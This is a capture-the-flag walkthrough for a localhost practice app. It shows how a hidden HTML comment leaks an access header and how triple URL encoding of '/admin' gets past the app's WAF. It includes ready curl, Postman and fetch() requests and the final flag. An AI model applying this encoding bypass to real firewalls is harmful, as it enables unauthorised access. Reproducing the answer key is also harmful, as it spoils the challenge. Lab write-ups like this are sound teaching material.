# 🏆 Tanglish CTF - Complete Solution Guide

## Challenge Overview
This CTF requires you to bypass a Web Application Firewall (WAF) using **Triple URL Encoding** and a **Custom HTTP Header**.

---

## 🔍 Step 1: Reconnaissance - Find the Hidden Hint

### Action:
Visit the fake login page and view the HTML source code.

**URL:** `http://localhost:3000/login`

### How to View Source:
- **In Browser:** Right-click → "View Page Source" (or press `Ctrl+U`)
- **In Browser DevTools:** Press `F12` → Go to "Elements" or "Inspector" tab

### What You'll Find:
Look at the bottom of the HTML source. You'll see a hidden HTML comment:

```html
<!-- SECRET: Machane! Access pannanum na 'X-Machan-Secret: thiruppu-kannadi' header venum! -->
```

**Translation:** To access admin, you need the header `X-Machan-Secret: thiruppu-kannadi`

---

## 🔐 Step 2: Understanding the WAF Protection

The server blocks `/admin` at THREE levels:

1. **Raw URL:** `/admin` → ❌ BLOCKED
2. **Single Decode:** `/%61dmin` → ❌ BLOCKED  
3. **Double Decode:** `/%2561dmin` → ❌ BLOCKED
4. **Triple Decode:** `/%252561dmin` → ✅ BYPASSES WAF (but needs header!)

### How Triple Encoding Works:

| Encoding Level | URL Path | Server Decodes To |
|---------------|----------|-------------------|
| Original | `/admin` | `/admin` (blocked) |
| Single Encode | `/%61dmin` | `/admin` (blocked) |
| Double Encode | `/%2561dmin` | `/%61dmin` → `/admin` (blocked) |
| **Triple Encode** | `/%252561dmin` | `/%2561dmin` → `/%61dmin` → `/admin` ✅ |

**Encoding Breakdown:**
- `a` = `%61` (URL encoded)
- `%` = `%25` (URL encoded)
- So `%61` becomes `%2561` (double encoded)
- And `%2561` becomes `%252561` (triple encoded)

---

## 🚀 Step 3: Crafting the Attack

You need TWO things:
1. **Triple-encoded URL:** `http://localhost:3000/%252561dmin`
2. **Custom Header:** `X-Machan-Secret: thiruppu-kannadi`

### ⚠️ Important:
- **Browser alone won't work!** You need a tool that can send custom HTTP headers.
- Recommended tools: **curl**, **Postman**, **Burp Suite**, or **Python requests**

---

## 💻 Solution Methods

### Method 1: Using curl (Command Line)

```bash
curl -H "X-Machan-Secret: thiruppu-kannadi" http://localhost:3000/%252561dmin
```

### Method 2: Using Postman

1. Open Postman
2. Create a new GET request
3. **URL:** `http://localhost:3000/%252561dmin`
4. Go to **Headers** tab
5. Add header:
   - **Key:** `X-Machan-Secret`
   - **Value:** `thiruppu-kannadi`
6. Click **Send**

### Method 3: Using Python (See solve.py)

Run the provided `solve.py` script:
```bash
python solve.py
```

### Method 4: Using Browser DevTools (Advanced)

1. Open DevTools (F12)
2. Go to **Console** tab
3. Paste this JavaScript:

```javascript
fetch('http://localhost:3000/%252561dmin', {
    headers: {
        'X-Machan-Secret': 'thiruppu-kannadi'
    }
})
.then(response => response.text())
.then(html => {
    document.open();
    document.write(html);
    document.close();
});
```

4. Press Enter

---

## 🎯 Expected Result

When successful, you'll see:

```
MACHAN! NEE LEGEND DA!
You bypassed Triple Encoding AND found the secret header!

"Indha ulagame unna paathu viyarkum!"

[Machan Find Pannita] ← Click this button
```

After clicking the button, the flag appears:

```
memes{legendary_triple_encode_master}
```

---

## 🛡️ What If You Get Errors?

### 403 Forbidden - "Double encoding won't work here!"
- You're using single or double encoding
- Solution: Use **triple encoding** `/%252561dmin`

### 401 Unauthorized - "Header enga machan?"
- You have the correct path but missing the header
- Solution: Add the header `X-Machan-Secret: thiruppu-kannadi`

### 404 Not Found
- Your encoding is wrong
- Double-check: `/%252561dmin` (that's `%25` + `25` + `61` + `dmin`)

---

## 🎓 Learning Points

1. **URL Encoding Layers:** Understand how multiple encoding layers can bypass WAF filters
2. **Custom Headers:** Learn that HTTP headers can be used for authentication/authorization
3. **Source Code Analysis:** Always check HTML comments and source code for hidden clues
4. **Tool Usage:** Practice using curl, Postman, or browser DevTools for web security testing

---

## 🏁 Flag Format

```
memes{legendary_triple_encode_master}
```

**Congratulations, Machan! You're a legend! 🎉**
